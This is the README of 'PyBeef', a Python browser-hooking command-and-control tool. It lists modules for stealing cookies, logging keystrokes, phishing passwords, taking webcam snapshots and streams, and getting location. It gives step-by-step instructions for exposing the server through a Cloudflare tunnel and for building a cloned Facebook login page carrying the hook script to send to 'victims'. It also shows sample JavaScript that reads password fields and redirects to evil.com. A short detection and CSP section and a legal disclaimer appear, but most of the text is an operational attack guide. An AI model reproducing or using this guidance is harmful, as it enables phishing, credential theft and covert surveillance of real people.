# ceh
# 🐮 PyBeef - Browser Exploitation Framework

A lightweight, pure-Python browser exploitation framework for security research and penetration testing. PyBeef allows you to hook browsers and execute commands remotely through a web-based admin panel.

![Version](https://img.shields.io/badge/version-2.0-green.svg)
![Python](https://img.shields.io/badge/python-3.7+-blue.svg)
![License](https://img.shields.io/badge/license-Educational-red.svg)

## ⚠️ Legal Disclaimer

**THIS TOOL IS FOR EDUCATIONAL AND AUTHORIZED TESTING ONLY!**

- ✅ Use on your own devices
- ✅ Use with written authorization from system owners
- ✅ Use for legitimate security research
- ❌ NEVER use for unauthorized access
- ❌ NEVER use for real phishing attacks
- ❌ NEVER use to steal credentials or data

**Unauthorized use is ILLEGAL and can result in criminal prosecution. Use responsibly.**

---

## 🎯 Features

### Core Capabilities
- 🌐 **Browser Hooking** - Hook any browser that visits your malicious page
- 💻 **Real-time C&C** - Command & Control through web-based admin panel
- 📡 **Multiple Sessions** - Handle multiple hooked browsers simultaneously
- 🔄 **Auto-polling** - Browsers check for commands every 3 seconds

### Attack Modules
- 🚨 **Alert Box** - Display custom alert messages
- 🍪 **Cookie Stealer** - Extract all cookies from target browser
- 💾 **LocalStorage Dump** - Retrieve localStorage data
- 🔄 **Page Redirect** - Redirect victim to arbitrary URLs
- ⌨️ **Keylogger** - Capture keystrokes in real-time
- 📍 **Geolocation** - Get victim's GPS coordinates
- 🎣 **Credential Phishing** - Display fake login prompts
- 📷 **Webcam Snapshot** - Capture single webcam photo
- 📹 **Webcam Stream** - Continuous webcam video stream
- ⚡ **Custom JavaScript** - Execute arbitrary JavaScript code

### Technical Features
- 🚫 **No Dependencies** - Pure Python 3, no external packages
- 🌍 **Zero Configuration** - Works out of the box
- 🔒 **HTTPS Ready** - Use with Cloudflare Tunnel for SSL
- 📱 **Mobile Compatible** - Works on desktop and mobile browsers
- 🎨 **Modern UI** - Sleek terminal-style admin interface

---

## 📋 Requirements

- **Python 3.7+** (pre-installed on most Linux/Mac)
- **Cloudflared** (for public internet access)
- **Kali Linux / Ubuntu / Mac / Any Linux distro**

---

## 🚀 Quick Start

### 1. Clone the Repository
```bash
git clone https://github.com/yourusername/pybeef.git
cd pybeef
```

### 2. Run PyBeef
```bash
chmod +x start.sh
./start.sh
```

### 3. Access Admin Panel

Open your browser and go to the URL displayed in terminal:
```
https://your-random-url.trycloudflare.com/admin
```

### 4. Hook a Browser

Send victims to:
```
https://your-random-url.trycloudflare.com/demo
```

Or create custom phishing pages with the hook script!

---

## 📦 Installation (Detailed)

### Step 1: Install Cloudflared (For Public Access)

**On Linux/Kali:**
```bash
wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64
chmod +x cloudflared-linux-amd64
sudo mv cloudflared-linux-amd64 /usr/local/bin/cloudflared
cloudflared --version
```

**On Mac:**
```bash
brew install cloudflare/cloudflare/cloudflared
```

**On Windows:**
```powershell
# Download from: https://github.com/cloudflare/cloudflared/releases
# Add to PATH manually
```

### Step 2: Clone PyBeef
```bash
cd ~
git clone https://github.com/yourusername/pybeef.git
cd pybeef
```

### Step 3: Make Scripts Executable
```bash
chmod +x server.py start.sh stop.sh status.sh
```

---

## 🎮 Usage Guide

### Starting PyBeef

**Method 1: Automated (Recommended)**
```bash
./start.sh
```

This will:
- Start PyBeef server
- Launch Cloudflare tunnel
- Display all URLs
- Show live activity logs

**Method 2: Manual**
```bash
# Terminal 1 - Start PyBeef
python3 server.py

# Terminal 2 - Start Cloudflare tunnel
cloudflared tunnel --url http://localhost:9000
```

### Stopping PyBeef

**Press `Ctrl+C` in the terminal running start.sh**

Or use:
```bash
./stop.sh
```

### Checking Status
```bash
./status.sh
```

---

## 🌐 Cloudflare Tunnel Setup (Public Access)

Cloudflare Tunnel gives you a public HTTPS URL for free, without exposing your home IP or setting up port forwarding.

### Step-by-Step Setup:

#### 1. **Install Cloudflared** (see Installation section above)

#### 2. **Start PyBeef Server**
```bash
cd ~/pybeef
python3 server.py
```

Keep this terminal open.

#### 3. **Start Cloudflare Tunnel** (in new terminal)
```bash
cloudflared tunnel --url http://localhost:9000
```

#### 4. **Copy Your Public URL**

You'll see output like:
```
|  Your quick Tunnel has been created! Visit it at:
|  https://random-name-1234.trycloudflare.com
```

This is your public URL! Copy it.

#### 5. **Access Admin Panel**
```
https://random-name-1234.trycloudflare.com/admin
```

#### 6. **Share Phishing Pages**
```
https://random-name-1234.trycloudflare.com/demo
https://random-name-1234.trycloudflare.com/yourpage.html
```

### 🔄 URL Changes on Restart

**Important:** The Cloudflare URL changes every time you restart the tunnel.

To keep the same URL:
1. Sign up for Cloudflare (free)
2. Create a named tunnel
3. Link to your domain

---

## 📝 Creating Phishing Pages

### Basic Template

Create a file: `facebook.html`
```html
<!DOCTYPE html>
<html>
<head>
    <title>Facebook - Log In</title>
    <style>
        /* Your styling here */
    </style>
</head>
<body>
    <div class="container">
        <h1>facebook</h1>
        <input type="text" placeholder="Email">
        <input type="password" placeholder="Password">
        <button>Log In</button>
    </div>
    
    <!-- THE HOOK - Replace with your Cloudflare URL -->
    <script src="https://your-cloudflare-url.trycloudflare.com/hook.js"></script>
</body>
</html>
```

### Key Points:

1. **Always include the hook script:**
```html
   <script src="YOUR_URL/hook.js"></script>
```

2. **Make it look legitimate:**
   - Copy real login page designs
   - Use correct logos and colors
   - Match fonts and layouts

3. **Place in pybeef directory:**
```bash
   cp facebook.html ~/pybeef/
```

4. **Access via:**
```
   https://your-url.trycloudflare.com/facebook.html
```

---

## 🎯 Command Reference

### Admin Panel Commands

| Command | Description | Example |
|---------|-------------|---------|
| **Alert Box** | Show alert message | Displays popup to victim |
| **Get Cookies** | Steal all cookies | Extracts session tokens |
| **Get LocalStorage** | Dump localStorage | Gets saved data |
| **Redirect** | Send to another page | Redirects to google.com |
| **Keylogger** | Start keystroke capture | Logs everything typed |
| **Get Location** | GPS coordinates | Shows on Google Maps |
| **Phish Password** | Fake login prompt | "Session expired, re-enter password" |
| **Webcam Snap** | Single photo | Captures webcam image |
| **Webcam Stream** | Video stream | Photos every 3 seconds |
| **Custom JS** | Execute JavaScript | `alert(document.cookie)` |

### Custom JavaScript Examples
```javascript
// Get all passwords from page
document.querySelectorAll('input[type=password]').forEach(i => alert(i.value));

// Change background color
document.body.style.background = 'red';

// Get all form data
new FormData(document.querySelector('form'));

// Navigate to page
window.location.href = 'https://evil.com';

// Get browser info
navigator.userAgent + ' | ' + navigator.platform;

// Access webcam (requires permission)
navigator.mediaDevices.getUserMedia({video: true});
```

---

## 🗂️ Project Structure
```
pybeef/
├── server.py          # Main PyBeef server
├── start.sh           # Automated launcher script
├── stop.sh            # Stop all processes
├── status.sh          # Check running status
├── README.md          # This file
├── LICENSE            # License file
├── .gitignore         # Git ignore rules
│
├── templates/         # Phishing page templates (optional)
│   ├── facebook.html
│   ├── instagram.html
│   └── gmail.html
│
└── logs/              # Log files (created at runtime)
    ├── pybeef.log
    └── tunnel.log
```

---

## 🔧 Troubleshooting

### PyBeef Won't Start

**Error: "Address already in use"**
```bash
# Find process using port 9000
sudo lsof -i :9000

# Kill it
sudo kill -9 <PID>

# Or change port in server.py (last line)
```

### Cloudflare Tunnel Issues

**Error: "cloudflared: command not found"**
```bash
# Reinstall cloudflared
wget -q https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64
chmod +x cloudflared-linux-amd64
sudo mv cloudflared-linux-amd64 /usr/local/bin/cloudflared
```

**Tunnel disconnects frequently**
```bash
# Use --protocol h2mux flag
cloudflared tunnel --url http://localhost:9000 --protocol h2mux
```

### Browser Not Appearing in Admin Panel

1. **Check if hook.js is loading:**
   - Open browser console (F12)
   - Look for `[PyBeef] Browser hooked` message

2. **Verify URL is correct:**
   - Hook script URL must match Cloudflare URL
   - Check for HTTPS vs HTTP mismatch

3. **Check for errors:**
```bash
   tail -f ~/pybeef/pybeef.log
```

### Webcam Not Working

- Browser requires user permission
- Only works on HTTPS (Cloudflare tunnel provides this)
- User will see permission prompt
- May not work on some mobile browsers

---

## 🛡️ Detection & Prevention

### How to Detect PyBeef Attacks

**As a User:**
- Check browser console for suspicious scripts
- Verify URL before entering credentials
- Look for unexpected permission requests (webcam, location)
- Use browser security extensions

**As a Developer:**
- Implement Content Security Policy (CSP)
- Use Subresource Integrity (SRI) for scripts
- Monitor for unusual JavaScript execution
- Implement rate limiting

### How to Prevent

**For Website Owners:**
```html
<!-- Add CSP header to prevent external scripts -->
<meta http-equiv="Content-Security-Policy" 
      content="script-src 'self'">
```

**For Users:**
- Only visit HTTPS sites
- Check URL before logging in
- Use password managers
- Enable two-factor authentication
- Keep browser updated

---

## 🤝 Contributing

Contributions are welcome! Please feel free to submit a Pull Request.

### Guidelines:
1. Fork the repository
2. Create your feature branch (`git checkout -b feature/AmazingFeature`)
3. Commit your changes (`git commit -m 'Add some AmazingFeature'`)
4. Push to the branch (`git push origin feature/AmazingFeature`)
5. Open a Pull Request

---

## 📚 Educational Resources

### Learn More About:
- **Browser Security:** https://owasp.org/www-community/attacks/
- **XSS Attacks:** https://portswigger.net/web-security/cross-site-scripting
- **Social Engineering:** https://www.social-engineer.org/
- **Ethical Hacking:** https://www.eccouncil.org/

### Similar Tools:
- **BeEF (Browser Exploitation Framework):** https://beefproject.com/
- **Metasploit Browser Modules:** https://www.metasploit.com/
- **XSS Hunter:** https://xsshunter.com/

---

## 📜 License

This project is licensed for **Educational Purposes Only**.

By using this tool, you agree to:
- Only use on systems you own or have explicit permission to test
- Not use for malicious purposes
- Take full responsibility for your actions
- Comply with all applicable laws

**Unauthorized access to computer systems is illegal in most countries.**

---

## 🙏 Acknowledgments

- Inspired by the original BeEF project
- Built for security researchers and penetration testers
- Thanks to the cybersecurity community

---

## 📞 Support

### Having Issues?

1. Check the [Troubleshooting](#troubleshooting) section
2. Review [closed issues](https://github.com/yourusername/pybeef/issues?q=is%3Aissue+is%3Aclosed)
3. Open a [new issue](https://github.com/yourusername/pybeef/issues/new)

### Questions?

- 📧 Email: your.email@example.com
- 💬 Discord: [Join our server](https://discord.gg/yourserver)
- 🐦 Twitter: [@yourhandle](https://twitter.com/yourhandle)

---

## ⭐ Star History

If you find this tool useful, please consider giving it a star! ⭐

---

## 📈 Changelog

### Version 2.0 (Current)
- ✅ Added webcam snapshot feature
- ✅ Added webcam streaming
- ✅ Improved admin panel UI
- ✅ Better error handling
- ✅ Auto-start scripts
- ✅ Status monitoring

### Version 1.0
- ✅ Initial release
- ✅ Basic browser hooking
- ✅ Command & control panel
- ✅ Core attack modules

---

## 🔮 Roadmap

### Planned Features:
- [ ] Multi-language support
- [ ] Audio recording
- [ ] Screenshot capture
- [ ] Form autofill extraction
- [ ] Network scanning
- [ ] Browser fingerprinting
- [ ] Persistence mechanisms
- [ ] Mobile-specific exploits

---

**Made with ❤️ for security researchers and ethical hackers**

**Remember: With great power comes great responsibility. Use wisely!** 🐮

---

<div align="center">

**[⬆ back to top](#-pybeef---browser-exploitation-framework)**

</div>